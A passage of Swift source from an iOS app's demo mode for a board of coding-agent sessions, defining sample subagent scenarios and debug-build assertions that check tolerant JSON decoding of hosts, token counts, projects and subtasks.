        "Plan the push-token migration for iOS 26", "Cache the project list on the server",
        "Audit the release notes", "Split the settings screen", "Check the Codex rollout schema",
        "Investigate why the SSE stream drops after the iPad wakes", "Speed up the usage chart",
        "Migrate checkout to the new design tokens", "Handle expired pairing codes", "Trim the hook's payload",
        "Fix listener reinstall leaving Focus stopped", "Move the importer to the queue",
        "Make the deploy wait for the migration", "Test the listener on Windows Terminal",
        "Fix the flaky upload test", "Port the stale card to Android",
        "Investigate failing proration tests in the billing worker", "Write the upgrade guide",
        "Drop the unused workspace index", "Document the focus protocol", "Group alerts by session",
        "Rename the events table's columns", "Remove the old polling path", "Session organization by agent",
        "Show the week's limit on the usage screen", "Fix the token refresh race in the auth middleware",
        "Review the privacy policy", "Add a tinted icon", "Sort the history by day", "Try the new test runner",
    ]

    // MARK: Subagent scenarios

    /// One of the subagent prototype's `SCENARIOS`: the card it judges, what
    /// that card's own session last said, and its subagents.
    struct SubtaskBoard {
        /// Whose subagents they are, which is what a tick starts more of.
        enum Kind { case agent, workflow, minimal, codex }

        /// The card that carries them: "F", or for Codex "X".
        var focus = "F"
        /// What the parent itself last said. The card's status and line are
        /// the server's reading of this and the subagents — see `derived`.
        let own: (status: AgentStatus, message: String)
        let kind: Kind
        var items: [(label: String, state: SubtaskState, activity: String)] = []
        /// Finished this turn.
        var done = 0

        /// Minimal mode: a card named by its folder, and subagents numbered
        /// from 3, two having finished before them.
        var minimal: Bool { kind == .minimal }
        var firstN: Int { minimal ? 3 : 1 }
        /// The parent's turn is over: `done`, or `idle` for a card a subagent
        /// made.
        var ownEnded: Bool { own.status == .done || own.status == .idle }
    }

    /// The board the launch asked for, when it asked for a subagent one.
    static var subtaskScenario: SubtaskBoard? {
        switch scenario {
        case .subtasks:
            SubtaskBoard(own: (.coding, "Editing SessionCardView.swift"), kind: .agent, items: [
                ("Run the migration tests", .testing, "Run the store migration tests"),
                ("Draft release notes", .coding, "Writing RELEASE-1.6.4.md"),
            ])
        case .subtasksTen:
            SubtaskBoard(own: (.planning, "Running the review-and-verify workflow"), kind: .workflow,
                         items: review, done: 15)
        case .subtasksThirty:
            SubtaskBoard(own: (.coding, "Editing BoardLayout.swift"), kind: .workflow,
                         items: thirty, done: 64 + 71 + 42 + 9)
        case .subtasksBlocked:
            SubtaskBoard(own: (.planning, "Running the review-and-verify workflow"), kind: .workflow,
                         items: review.map {
                             $0.label != "verify:hook" ? $0
                                 : (label: $0.label, state: SubtaskState.blocked, activity: "Approve: npm test -- hook")
                         },
                         done: 15)
        case .subtasksFailed:
            SubtaskBoard(own: (.coding, "Editing RELEASE-1.6.4.md"), kind: .agent, items: [
                ("Run the migration tests", .testing, "Run the store migration tests"),
                ("Audit the Android strings", .failed, "Stopped: API error (overloaded)"),
                ("Draft release notes", .coding, "Writing RELEASE-1.6.4.md"),
            ], done: 4)
        case .subtasksFinished:
            SubtaskBoard(own: (.coding, "Editing BoardLayout.swift"), kind: .workflow, done: 12)
        case .subtasksBackground:
            SubtaskBoard(own: (.done, "Turn finished"), kind: .agent, items: [
                ("Watch the Android CI build", .testing, "gh run watch 1841 — 6 of 9 jobs"),
                ("Sweep docs for stale flags", .coding, "Editing docs.html"),
            ], done: 3)
        case .subtasksNested:
            SubtaskBoard(own: (.planning, "Running the implement workflow"), kind: .workflow, items: [
                ("implement:server", .coding, "Editing store.ts"),
                ("implement:ios", .coding, "Editing SessionCardView.swift"),
                // Started by implement:server, two levels down. Listed flat.
                ("Find every Focus call site", .planning, "Search listener for focus calls"),
                ("implement:web", .coding, "Editing app.js"),
            ], done: 18 + 6)
        case .subtasksMinimal:
            SubtaskBoard(own: (.coding, "Edit"), kind: .minimal, items: [
                ("Subagent 3", .testing, "Bash"),
                ("Subagent 4", .coding, "Edit"),
                ("Subagent 5", .planning, "WebFetch"),
                ("Subagent 6", .coding, "Write"),
            ], done: 2)
        case .subtasksCodex:
            SubtaskBoard(focus: "X", own: (.coding, "Editing merge.rs"), kind: .codex, items: [
                ("Feynman", .testing, "cargo test -p indexer"),
                ("Noether", .coding, "Editing shard.rs"),
                ("Hypatia", .planning, "Reading docs.rs"),
            ], done: 2)
        case .subtasksLong:
            // Agent-tool descriptions at their real lengths on the owner's
            // Mac: 52 characters is the p90, 23 the median.
            SubtaskBoard(own: (.coding, "Editing listener.ts"), kind: .agent, items: [
                ("Find why the listener reinstall leaves Focus stopped", .planning,
                 "Search listener.ts for reinstall paths"),
                ("Run the migration tests", .testing, "Run the store migration tests"),
                ("Check the Codex rollout schema for sub-agent ids", .planning,
                 "Reading developers.openai.com"),
            ], done: 2)
        case .demo, .busy, .lopsided, .solo, .three, .threeLimits, .long, .empty,
             .projects, .manyprojects, .moved, .noproject, .kanban, .kanbanFifty:
            nil
        }
    }

    /// The prototype's `THIRTY`: a session at its peak on the owner's Mac,
    /// across four workflows and the Agent tool.
    private static let thirty: [(label: String, state: SubtaskState, activity: String)] = [
        ("implement:server", .coding, "Editing store.ts"),
        ("implement:hook", .coding, "Editing agstatus-hook.js"),
        ("implement:ios", .coding, "Editing SessionCardView.swift"),
        ("implement:android", .coding, "Editing SessionCard.kt"),
        ("implement:web", .coding, "Editing card.css"),
        ("implement:docs", .coding, "Editing docs.html"),
        ("test:server", .testing, "npm test -- store"),
        ("test:hook", .testing, "Run hook tests — 214 passed"),
        ("test:ios", .testing, "xcodebuild test -scheme AgStatus"),
        ("test:android", .testing, "./gradlew testDebugUnitTest"),
        ("review:server", .planning, "Search store.ts for agent_id"),
        ("review:hook", .planning, "Reading code.claude.com"),
        ("review:ios", .coding, "Editing BoardView.swift"),
        ("review:android", .planning, "Search for SessionCard usages"),
        ("review:web", .planning, "Search app.js for paint()"),
        ("review:privacy", .planning, "Search payloads for prompt text"),
        ("verify:server", .testing, "Run the e2e suite"),
        ("verify:hook", .testing, "Run the payload fixtures"),
        ("verify:ios", .testing, "Snapshot the card at three widths"),
        ("verify:android", .testing, "Run the screenshot tests"),
        ("verify:web", .testing, "Run the card fixtures"),
        ("verify:migration", .testing, "Run the migration on a copy"),
        ("Map the SubagentStart payload", .planning, "Searching: SubagentStart agent_type"),
        ("Check the Codex rollout schema", .planning, "Reading github.com"),
        ("Draft the 1.7 release notes", .coding, "Writing RELEASE-1.7.0.md"),
        ("Audit push copy for subtasks", .coding, "Editing NotificationManager.swift"),
        ("map:sizing", .planning, "Count subagents per session"),
        ("map:limits", .planning, "Search for the webhook budget"),
        ("map:minimal", .planning, "Search the hook for MINIMAL"),
        ("map:codex", .planning, "Reading developers.openai.com"),
    ]

    /// The prototype's `BASE`: an ordinary board, so the eye goes to the one
    /// card being judged. Claude sessions carry titles, as they do since
    /// 1.6.1; Codex sessions are never titled and keep their folder names.
    private static func subtaskBoard(_ board: SubtaskBoard, now: Int64) -> [Session] {
        func host(_ machine: Host.Machine) -> Host {
            Host(machine: machine, app: Host.App(slug: "agterm", name: "agterm", kind: "terminal"))
        }
        func card(_ id: String, _ source: String, _ name: String, _ status: AgentStatus, _ message: String,
                  age: Int64, machine: Host.Machine, project: String? = nil, tokens: Int64) -> Session {
            Session(id: id, name: name, status: status, message: message, project: project ?? name,
                    source: source, createdAt: now - (age + 40 * 60) * 1000, updatedAt: now - age * 1000,
                    host: host(machine), tokens: tokens)
        }
        let base = [
            card("F", "claude", "Session organization by agent", .coding, "Editing BoardLayout.swift",
                 age: 10, machine: laptopMachine, project: "claude-status", tokens: 1_100_000),
            card("L", "claude", "Fix listener reinstall leaving Focus stopped", .testing,
                 "Run the listener test suite", age: 70, machine: studioMachine, project: "claude-status",
                 tokens: 912_400),
            card("P", "claude", "Plan the push-token migration", .planning, "Searching: APNs token rotation",
                 age: 300, machine: onlineMachine, project: "acme-ios", tokens: 88_100),
            card("R", "claude", "Release notes for 1.6.3", .done, "Turn finished",
                 age: 1860, machine: studioMachine, project: "claude-status", tokens: 220_500),
            card("land", "codex", "landing", .coding, "Editing pricing.tsx",
                 age: 20, machine: onlineMachine, tokens: 312_700),
            card("sdk", "codex", "sdk-python", .testing, "pytest -k retry",
                 age: 120, machine: studioMachine, tokens: 540_300),
            card("X", "codex", "search-indexer", .testing, "cargo test — 212 passed",
                 age: 200, machine: studioMachine, tokens: 2_100_000),
        ]
        let items = board.items.enumerated().map { index, item in
            Subtask(id: "k\(board.firstN + index)", n: board.firstN + index, label: item.label,
                    state: item.state, activity: item.activity)
        }
        return base.map { session in
            guard session.id == board.focus else {
                // AGSTATUS_DEMO_BLOCK reaches the cards around the subagents'
                // one too: on the iPad, a tall card beside two blocked ones.
                guard blockedForScreenshots.contains(session.id) else { return session }
                var blocked = session
                blocked.status = .blocked
                blocked.message = "Waiting for approval"
                return blocked
            }
            var focus = session
            // "just now", and so first in its project's section.
            focus.updatedAt = now - 5_000
            if board.minimal {
                // Minimal mode sends no titles: the card is its folder's name.
                focus.name = "claude-status"
                focus.project = "claude-status"
            }
            return withSubtasks(focus, items: items, done: board.done, on: board)
        }
    }

    /// `session` carrying these subagents, read as the server reads them:
    /// the card's status and line derived from its own reading and theirs,
    /// and the block shown only where the server would show it.
    private static func withSubtasks(_ session: Session, items: [Subtask], done: Int,
                                     on board: SubtaskBoard) -> Session {
        var next = session
        let reading = derived(own: board.own, items: items)
        next.status = reading.status
        next.message = reading.message
        let live = items.contains { $0.state != .failed }
        let shown = !items.isEmpty || (done > 0 && !board.ownEnded)
        next.subtasks = shown
            ? Subtasks(items: items, done: done, turnEnded: board.ownEnded && live)
            : nil
        return next
    }

    /// What a tick starts, by whose subagents they are — the prototype's
    /// `STARTS`.
    private static func starts(_ kind: SubtaskBoard.Kind) -> [(label: String, state: SubtaskState, activity: String)] {
        switch kind {
        case .agent:
            [("Check the Android build", .testing, "Run ./gradlew assembleDebug"),
             ("Summarize the hook diff", .planning, "Searching: SubagentStop")]
        case .workflow:
            [("verify:android", .testing, "Run ./gradlew lint"), ("verify:docs", .coding, "Editing docs.html")]
        case .minimal:
            [("", .testing, "Bash"), ("", .coding, "Edit")]
        case .codex:
            [("Lovelace", .coding, "Editing shard.rs"), ("Turing", .testing, "cargo test -p merge")]
        }
    }

    /// The card with subagents, a tick on: one starts, one finishes, or one is
    /// blocked — or let go, if one already is. Those are what move a row, and
    /// nothing else about them changes here. A subagent also posts what it is
    /// doing within its state, at most once a minute, but that is written in
    /// place and moves nothing. After its turn a parent starts nothing, and
    /// Codex never runs more than three.
    private static func advanceSubtasks(_ session: Session, on board: SubtaskBoard, at now: Int64) -> Session {
        guard let subtasks = session.subtasks else { return session }
        var items = subtasks.items
        var done = subtasks.done
        let canStart = !board.ownEnded && (board.kind != .codex || items.count < 3)
        let working = items.indices.filter { items[$0].state.isWorking }
        let blocked = items.firstIndex { $0.state == .blocked }

        switch Int.random(in: canStart ? 0...2 : 1...2) {
        case 0:
            let n = nextOrdinal(items: items, done: done)
            let start = starts(board.kind)[n % 2]
            items.append(Subtask(id: "k\(n)", n: n, label: start.label.isEmpty ? "Subagent \(n)" : start.label,
                                 state: start.state, activity: start.activity))
        case 1 where !working.isEmpty:
            if let index = working.randomElement() {
                items.remove(at: index)
                done += 1
            }
        default:
            if let blocked {
                items[blocked].state = .testing
                items[blocked].activity = board.minimal ? "Bash" : "Run the suite — 214 passed"
            } else if let index = working.last {
                items[index].state = .blocked
                items[index].activity = board.minimal ? "Needs approval"
                    : board.kind == .codex ? "Approve: cargo publish --dry-run"
                    : "Claude needs your permission to use Bash"
            }
        }
        var next = withSubtasks(session, items: items, done: done, on: board)
        next.updatedAt = now
        return next
    }

    /// The prototype's `TIMELINE` for the card being judged: its own history,
    /// newest first, after the reading it is in now — which is the wire's,
    /// so it can read `testing · 2 subagents still running` under a WORKING
    /// capsule, as a real timeline does.
    private static func subtaskTimeline(for session: Session) -> [HistoryEvent] {
        let steps: [(AgentStatus, String, Int64)] = [
            (.idle, "Session started", 26),
            (.planning, "Plan subtasks on session cards", 25),
            (.testing, "Run the board layout tests — 46 passed", 8),
            (.coding, "Editing BoardLayout.swift", 3),
        ]
        var events = steps.enumerated().map { index, step in
            HistoryEvent(seq: Int64(index), status: step.0, message: step.1,
                         at: session.updatedAt - step.2 * 60_000)
        }
        events.append(HistoryEvent(seq: Int64(steps.count), status: session.status, message: session.message,
                                   at: session.updatedAt))
        return events.reversed()
    }
    #endif

    // MARK: Decoding checks

    #if DEBUG
    /// The project has no unit-test target, so the Focus wire models are
    /// checked here, when demo mode starts in a debug build: a null, absent
    /// or malformed host leaves `host == nil` (never a dropped card), an
    /// unknown enum value is kept as `.other` rather than failing the frame,
    /// and a session survives an encode/decode round trip.
    static func verifyFocusDecoding() {
        let decoder = JSONDecoder()
        func session(_ json: String) -> Session? {
            try? decoder.decode(Session.self, from: Data(json.utf8))
        }

        // host: null / absent / not an object / no machine / blank id → nil.
        assert(session(#"{"id":"s","host":null}"#)?.host == nil, "null host")
        assert(session(#"{"id":"s"}"#)?.host == nil, "absent host")
        assert(session(#"{"id":"s","host":"agterm"}"#)?.host == nil, "string host")
        assert(session(#"{"id":"s","host":{"app":{"slug":"agterm"}}}"#)?.host == nil, "host without machine")
        assert(session(#"{"id":"s","host":{"machine":{"id":""}}}"#)?.host == nil, "blank machine id")
        assert(session(#"{"id":"s","host":null}"#) != nil, "the card itself still decodes")

        // A full host, and one with only the machine id.
        let full = session(#"{"id":"s","host":{"machine":{"id":"9f2c","name":"Mac"},"app":{"slug":"agterm","name":"agterm","kind":"terminal"}}}"#)
        assert(full?.host == Host(machine: Host.Machine(id: "9f2c", name: "Mac"),
                                  app: Host.App(slug: "agterm", name: "agterm", kind: "terminal")),
               "full host")
        let bare = session(#"{"id":"s","host":{"machine":{"id":"9f2c"}}}"#)?.host
        assert(bare?.machine.name == "" && bare?.app.slug == "other" && bare?.app.kind == "unknown",
               "bare host defaults")

        // Round trip: what we encode decodes to the same session.
        if let full, let data = try? JSONEncoder().encode(full) {
            assert((try? decoder.decode(Session.self, from: data)) == full, "host round trip")
        } else {
            assertionFailure("session encode")
        }

        // Presence: an offline frame has no name; timestamps may be floats.
        let frames = try? decoder.decode(
            [MachinePresence].self,
            from: Data(#"[{"id":"a","name":"Mac","online":true,"since":1},{"id":"b","online":false,"lastSeen":5.0}]"#.utf8))
        assert(frames?.count == 2 && frames?[0].online == true && frames?[0].name == "Mac", "online frame")
        assert(frames?[1].online == false && frames?[1].name == nil && frames?[1].lastSeen == 5, "offline frame")

        // Acks: known enums map, unknown ones are kept, nulls are nil.
        let known = try? decoder.decode(
            CommandAck.self,
            from: Data(#"{"id":"c","session_id":"s","machine_id":"m","type":"focus","result":"failed","reach":null,"reason":"not-running"}"#.utf8))
        assert(known?.result == .failed && known?.reach == nil && known?.reason == .notRunning, "known ack")
        let unknown = try? decoder.decode(
            CommandAck.self,
            from: Data(#"{"id":"c","session_id":"s","type":"warp","result":"levitated","reach":"orbit","reason":"gremlins"}"#.utf8))
        assert(unknown?.type == .other("warp") && unknown?.result == .other("levitated"), "unknown ack values")
        assert(unknown?.reach == .other("orbit") && unknown?.reason == .other("gremlins"), "unknown ack values")
        assert(unknown?.reason?.rawValue == "gremlins" && CommandReason.appNotRunning.rawValue == "app-not-running",
               "raw values")
        assert(CommandReason(rawValue: "app-not-running") == .appNotRunning, "wire names")

        // Command status: state enum with the same tolerance; the receipt defaults to delivered.
        let status = try? decoder.decode(
            CommandStatus.self,
            from: Data(#"{"id":"c","state":"done","result":"focused","reach":"pane","reason":null}"#.utf8))
        assert(status?.state == .done && status?.result == .focused && status?.reach == .pane, "status")
        assert((try? decoder.decode(CommandStatus.self, from: Data(#"{"id":"c","state":"warped"}"#.utf8)))?.state
               == .other("warped"), "unknown state")
        let receipt = try? decoder.decode(CommandReceipt.self, from: Data(#"{"id":"c"}"#.utf8))
        assert(receipt?.delivered == true, "receipt default")
        assert((try? decoder.decode(CommandReceipt.self, from: Data(#"{"id":"c","delivered":false}"#.utf8)))?.delivered
               == false, "receipt false")
    }

    /// The `tokens` contract, checked alongside the Focus models when demo mode
    /// starts in a debug build.
    ///
    /// Absence is what these guard. The server omits the key entirely whenever
    /// it has no figure — reporting off, a third-party agent, nothing heard
    /// yet, a total aged out — and a client that quietly turned that into 0
    /// would tell the owner a session that has been running all evening spent
    /// nothing. Everything else here is the tolerance the rest of this file
    /// already insists on: one odd value must never cost a whole card.
    static func verifyTokenDecoding() {
        let decoder = JSONDecoder()
        func session(_ json: String) -> Session? {
            try? decoder.decode(Session.self, from: Data(json.utf8))
        }

        // Absent / null / wrong type / negative → no figure, and the card still decodes.
        assert(session(#"{"id":"s"}"#)?.tokens == nil, "absent tokens")
        assert(session(#"{"id":"s","tokens":null}"#)?.tokens == nil, "null tokens")
        assert(session(#"{"id":"s","tokens":"48200"}"#)?.tokens == nil, "string tokens")
        assert(session(#"{"id":"s","tokens":-5}"#)?.tokens == nil, "negative tokens")
        assert(session(#"{"id":"s","tokens":"48200"}"#) != nil, "the card itself still decodes")

        // Zero is a REPORTED figure, not the absent case.
        assert(session(#"{"id":"s","tokens":0}"#)?.tokens == 0, "zero is a figure")
        // JavaScript emits both number shapes.
        assert(session(#"{"id":"s","tokens":48200}"#)?.tokens == 48_200, "integer tokens")
        assert(session(#"{"id":"s","tokens":48200.0}"#)?.tokens == 48_200, "float tokens")

        // A session with no figure encodes without the key, so a round trip
        // through this client cannot turn "unknown" into "zero" either.
        if let bare = session(#"{"id":"s"}"#), let data = try? JSONEncoder().encode(bare) {
            assert(!String(decoding: data, as: UTF8.self).contains("tokens"), "absent tokens stay absent")
        } else {
            assertionFailure("session encode")
        }

        // Glance formatting: one decimal from a thousand up, a raw count below
        // it, and never a unit the reader has to convert themselves.
        assert(Session.tokensLabel(for: 0) == "0", "zero")
        assert(Session.tokensLabel(for: 907) == "907", "below a thousand")
        assert(Session.tokensLabel(for: 48_200) == "48.2K", "thousands")
        assert(Session.tokensLabel(for: 486_200) == "486.2K", "hundreds of thousands")
        assert(Session.tokensLabel(for: 999_999) == "1.0M", "never 1000.0K")
        assert(Session.tokensLabel(for: 1_438_000) == "1.4M", "millions")
        assert(Session.tokensLabel(for: 999_999_999) == "1.0B", "never 1000.0M")
        assert(Session(id: "s", name: "", status: .idle, message: "", project: "",
                       createdAt: 0, updatedAt: 0).tokensLabel == nil, "no figure, no label")
    }

    /// The `homeProject` contract, checked beside the decoders above when
    /// demo mode starts in a debug build.
    ///
    /// A server older than 1.7.0 sends no such key, and its cards must decode
    /// as they always did and be grouped by their live folder. The tolerance
    /// is the rest of this file's: one odd value must never cost a card, let
    /// alone the snapshot carrying it. The web's and Android's tests take the
    /// same cases.
    static func verifyProjectDecoding() {
        let decoder = JSONDecoder()
        func session(_ json: String) -> Session? {
            try? decoder.decode(Session.self, from: Data(json.utf8))
        }
        // Absent, null, a number, an object: no pin, the card decodes, and it
        // is grouped by where it is.
        for raw in [#"{"id":"s","project":"web"}"#, #"{"id":"s","project":"web","homeProject":null}"#,
                    #"{"id":"s","project":"web","homeProject":7}"#, #"{"id":"s","project":"web","homeProject":{}}"#] {
            assert(session(raw)?.homeProject == "", "no pin: \(raw)")
            assert(session(raw)?.projectKey == .folder("web"), "the live folder: \(raw)")
        }
        // A pin, and a cd since: the section is the pin, the place the cd.
        let pinned = session(#"{"id":"s","name":"Add rate limiting to /login","project":"web","homeProject":"acme-api"}"#)
        assert(pinned?.homeProject == "acme-api" && pinned?.projectKey == .folder("acme-api")
               && pinned?.movedTo == "web", "pinned, and moved")
        // The server's word for no folder, and a UUID the hook passed on.
        let desktop = session(#"{"id":"s","name":"Codex","source":"codex","project":"","homeProject":""}"#)
        assert(desktop?.projectKey == ProjectKey.noProject, "Codex at /")
        let scratch = session(#"{"id":"s","source":"codex","project":"0F3C2A1E-6B4D-4E8F-9A7B-1C2D3E4F5A6B"}"#)
        assert(scratch?.projectKey == ProjectKey.noProject && scratch?.movedTo == nil, "a scratch folder")
        // What the shipped legacy shell hook posts for a session started at
        // /, from a server too old to pin a folder: no project, not "/".
        let root = session(#"{"id":"s","name":"Codex","source":"codex","project":"/"}"#)
        assert(root?.projectKey == ProjectKey.noProject && root?.movedTo == nil, "a session started at /")
        // Round trip: the pin survives this client, and no pin stays none.
        if let pinned, let data = try? JSONEncoder().encode(pinned) {
            assert((try? decoder.decode(Session.self, from: data)) == pinned, "homeProject round trip")
        } else {
            assertionFailure("session encode")
        }
        // A snapshot mixing servers' shapes still yields every card.
        let snapshot = try? decoder.decode([Session].self, from: Data(#"""
            [{"id":"a","homeProject":"api"},{"id":"b","homeProject":false},{"id":"c"}]
            """#.utf8))
        assert(snapshot?.map(\.homeProject) == ["api", "", ""], "the snapshot survives")
    }

    /// The `subtasks` contract and the readings made from it, checked beside
    /// the decoders above when demo mode starts in a debug build.
    ///
    /// The tolerance is what these guard. A snapshot is one array: a throw
    /// from any card's subagents would drop the whole board, so a malformed
    /// block is no block, a malformed item costs that item alone, and a state
    /// or a count this build cannot read falls back rather than failing. The
    /// Android client's ApiParsingTest carries the same cases.
    static func verifySubtaskDecoding() {
        let decoder = JSONDecoder()
        func session(_ json: String) -> Session? {
            try? decoder.decode(Session.self, from: Data(json.utf8))
        }
        let a = #"{"id":"3f9c1e07b2d4a85c6e1f0a92","n":3,"label":"review:hook","state":"testing","activity":"Run hook tests"}"#
        let b = #"{"id":"a0d5b8e1c2f34a6b7d8e9f01","n":4,"label":"review:listener","state":"coding","activity":"Editing listener.ts"}"#
        let c = #"{"id":"9b2e7c4d1a0f3e5b6c8d7a90","n":9,"label":"verify:hook","state":"blocked","activity":"Approve: Run the hook suite"}"#

        // Absent, null, a string, a number, an array, or an empty block: no
        // block, and the card itself still decodes as today's card.
        for raw in [#"{"id":"s"}"#, #"{"id":"s","subtasks":null}"#, #"{"id":"s","subtasks":"x"}"#,
                    #"{"id":"s","subtasks":7}"#, #"{"id":"s","subtasks":[]}"#,
                    #"{"id":"s","subtasks":{"items":[],"done":0}}"#, #"{"id":"s","subtasks":{}}"#] {
            assert(session(raw) != nil, "the card decodes: \(raw)")
            assert(session(raw)?.subtasks == nil, "no block: \(raw)")
        }

        // The spec's example, whole.
        let full = session(#"{"id":"s","status":"blocked","message":"Needs approval: verify:hook","subtasks":{"turnEnded":false,"running":9,"blocked":1,"failed":0,"done":15,"items":[\#(a),\#(b),\#(c)]}}"#)
        assert(full?.subtasks?.items.map(\.n) == [3, 4, 9], "items in start order")
        assert(full?.subtasks?.running == 9 && full?.subtasks?.blocked == 1 && full?.subtasks?.done == 15,
               "counts are the server's, not the items'")
        assert(full?.subtasks?.items.last == Subtask(id: "9b2e7c4d1a0f3e5b6c8d7a90", n: 9, label: "verify:hook",
                                                     state: .blocked, activity: "Approve: Run the hook suite"),
               "an item, field by field")

        // A malformed item costs that item and no other: no id, a blank id, an
        // id the server could not send, no ordinal, ordinal 0, a fractional
        // one, not an object at all.
        let bad = [#"{"n":2,"label":"x"}"#, #"{"id":"","n":2}"#, #"{"id":"has space","n":2}"#,
                   #"{"id":"\#(String(repeating: "a", count: 65))","n":2}"#, #"{"id":"k1"}"#,
                   #"{"id":"k2","n":0}"#, #"{"id":"k3","n":2.5}"#, #""string""#, "7", "null", "[]"]
        let mixed = session(#"{"id":"s","subtasks":{"done":1,"items":[\#(a),\#(bad.joined(separator: ",")),\#(b)]}}"#)
        assert(mixed?.subtasks?.items.map(\.n) == [3, 4], "bad items dropped, good ones kept")
        // Missing counts are derived from what survived; `done` is the one
        // the items cannot say, and falls back to nothing finished.
        let derivedCounts = session(#"{"id":"s","subtasks":{"items":[\#(a),\#(b),\#(c)]}}"#)?.subtasks
        assert(derivedCounts?.running == 2 && derivedCounts?.blocked == 1 && derivedCounts?.failed == 0
               && derivedCounts?.done == 0 && derivedCounts?.turnEnded == false, "missing counts derived")
        let malformedCounts = session(#"{"id":"s","subtasks":{"running":"9","blocked":-1,"failed":1.5,"done":"x","turnEnded":"yes","items":[\#(a),\#(c)]}}"#)?.subtasks
        assert(malformedCounts?.running == 1 && malformedCounts?.blocked == 1 && malformedCounts?.failed == 0
               && malformedCounts?.done == 0 && malformedCounts?.turnEnded == false, "malformed counts derived")
        // Integral floats are counts like any other, as JavaScript sends them.
        assert(session(#"{"id":"s","subtasks":{"done":12.0,"items":[]}}"#)?.subtasks?.done == 12, "float counts")

        // An unknown state is planning, and the row is kept; a missing label
        // is the server's own "Subagent N"; a missing activity is none.
        let lenient = session(#"{"id":"s","subtasks":{"items":[{"id":"k7","n":7,"state":"researching"},{"id":"k8","n":8,"label":"","state":5}]}}"#)?.subtasks
        assert(lenient?.items.map(\.state) == [.planning, .planning], "unknown states are planning")
        assert(lenient?.items.map(\.label) == ["Subagent 7", "Subagent 8"], "no label is Subagent N")
        assert(lenient?.items.allSatisfy { $0.activity.isEmpty } == true, "no activity is none")
        assert(lenient?.running == 2, "and they count as running")
        // The same subagent twice is one row.
        assert(session(#"{"id":"s","subtasks":{"items":[\#(a),\#(a)]}}"#)?.subtasks?.items.count == 1, "duplicates")
        // Only finished ones: the count-only block still shows.
        assert(session(#"{"id":"s","subtasks":{"items":[],"done":12}}"#)?.subtasks?.done == 12, "count only")

        // A snapshot whose cards carry one bad item each, and one card whose
        // block is garbage, still yields every card.
        let snapshot = try? decoder.decode([Session].self, from: Data(#"""
            [{"id":"one","subtasks":{"items":[\#(a),{"n":1}]}},
             {"id":"two","subtasks":"garbage"},
             {"id":"three","subtasks":{"items":[7,\#(c)],"done":2}}]
            """#.utf8))
        assert(snapshot?.map(\.id) == ["one", "two", "three"], "the snapshot survives")
        assert(snapshot?.map { $0.subtasks?.items.count ?? -1 } == [1, -1, 1], "each card keeps its good items")

        // Round trip: what this client encodes decodes to the same session,
        // and a card with no block encodes without the key.
        if let full, let data = try? JSONEncoder().encode(full) {
            assert((try? decoder.decode(Session.self, from: data)) == full, "subtasks round trip")
        } else {
            assertionFailure("session encode")
        }
        if let bare = session(#"{"id":"s"}"#), let data = try? JSONEncoder().encode(bare) {
            assert(!String(decoding: data, as: UTF8.self).contains("subtasks"), "no block stays absent")
        }

        // The card's reading. WORKING only while the turn is over, a subagent
        // works, and the card is not blocked — blocked outranks it.
        func card(_ status: AgentStatus, turnEnded: Bool, items: [SubtaskState]) -> Session {
            let subtasks = Subtasks(items: items.enumerated().map {
                Subtask(id: "k\($0.offset + 1)", n: $0.offset + 1, label: "x", state: $0.element, activity: "")
            }, done: 0, turnEnded: turnEnded)
            return Session(id: "s", name: "s", status: status, message: "", project: "",
                           createdAt: 0, updatedAt: 0, subtasks: subtasks)
        }
        let plain = Session(id: "s", name: "s", status: .coding, message: "", project: "", createdAt: 0, updatedAt: 0)
        assert(plain.displayStatus == .coding && !plain.isStaleExempt, "no subagents: the status as sent")
        let readings: [(Session, DisplayStatus, Bool)] = [
            (card(.testing, turnEnded: true, items: [.testing, .coding]), .working, true),
            (card(.coding, turnEnded: false, items: [.coding]), .coding, true),
            (card(.blocked, turnEnded: true, items: [.blocked, .coding]), .blocked, true),
            (card(.blocked, turnEnded: false, items: [.blocked]), .blocked, false),
            (card(.done, turnEnded: false, items: [.failed]), .done, false),
            (card(.planning, turnEnded: false, items: []), .planning, false),
        ]
        for (index, row) in readings.enumerated() {
            assert(row.0.displayStatus == row.1, "display status, row \(index)")
            // Stale is never applied while a subagent runs: it can work in
            // silence for minutes, and the server is the judge of that.
            assert(row.0.isStaleExempt == row.2, "stale exemption, row \(index)")
        }
        assert(DisplayStatus.working.isActive && DisplayStatus.coding.isActive && !DisplayStatus.done.isActive,
               "working is an active reading")
        assert(DisplayStatus.allCases.compactMap(\.agentStatus) == AgentStatus.allCases, "six of seven are the wire's")
        assert(Theme.symbol(for: DisplayStatus.working) == "arrow.triangle.branch"
               && Theme.symbol(for: DisplayStatus.blocked) == Theme.symbol(for: AgentStatus.blocked), "marks")
        assert(Theme.symbol(for: SubtaskState.failed) == "xmark.circle", "failed's mark")

        // The demo's own derivation agrees with the server's rule.
        let two = [Subtask(id: "k1", n: 1, label: "verify:hook", state: .blocked, activity: ""),
                   Subtask(id: "k2", n: 2, label: "b", state: .blocked, activity: ""),
                   Subtask(id: "k3", n: 3, label: "c", state: .testing, activity: "")]
        assert(derived(own: (.coding, "x"), items: two) == (.blocked, "Needs approval: verify:hook +1"), "blocked")
        assert(derived(own: (.blocked, "Needs input"), items: two) == (.blocked, "Needs input"), "own block kept")
        assert(derived(own: (.done, "Turn finished"), items: [two[2]]) == (.testing, "1 subagent still running"),
               "after the turn")
        assert(derived(own: (.coding, "x"), items: [two[2]]) == (.coding, "x"), "own reading")

        // Nor does it hand out an ordinal twice, which the server never does:
        // with minimal mode's Subagent 6 just finished, the next is 7.
        func listed(_ ordinals: [Int]) -> [Subtask] {
            ordinals.map { Subtask(id: "k\($0)", n: $0, label: "Subagent \($0)", state: .coding, activity: "") }
        }
        assert(nextOrdinal(items: listed([3, 4, 5, 6]), done: 2) == 7, "minimal: after the four on show")
        assert(nextOrdinal(items: listed([3, 4, 5]), done: 3) == 7, "the highest just finished: not its number")
        assert(nextOrdinal(items: listed(Array(1...10)), done: 15) == 26, "past the finished ones too")
        assert(nextOrdinal(items: [], done: 12) == 13, "every row finished")
        assert(nextOrdinal(items: listed([1, 2]), done: 0) == 3, "nothing finished yet")
    }

    /// The `subtasks` contract against the server itself, checked beside
    /// `verifySubtaskDecoding` when demo mode starts in a debug build.
    ///
    /// That table holds this client to the spec; this one holds it to what a
    /// 1.7 server actually sends. The sessions below are the snapshot frame
    /// of `GET /events` from the merged 1.7 server, seeded with the hook's own
    /// rules: a workflow of ten and one of thirty, one subagent waiting on
    /// approval and then two, a failure, every row finished, the turn over
    /// with two still working, the report hold, minimal mode, Codex, labels
    /// at their real lengths, and a card with no subagents. Each carries the
    /// `homeProject` the server pinned for it. Joined into one array they are
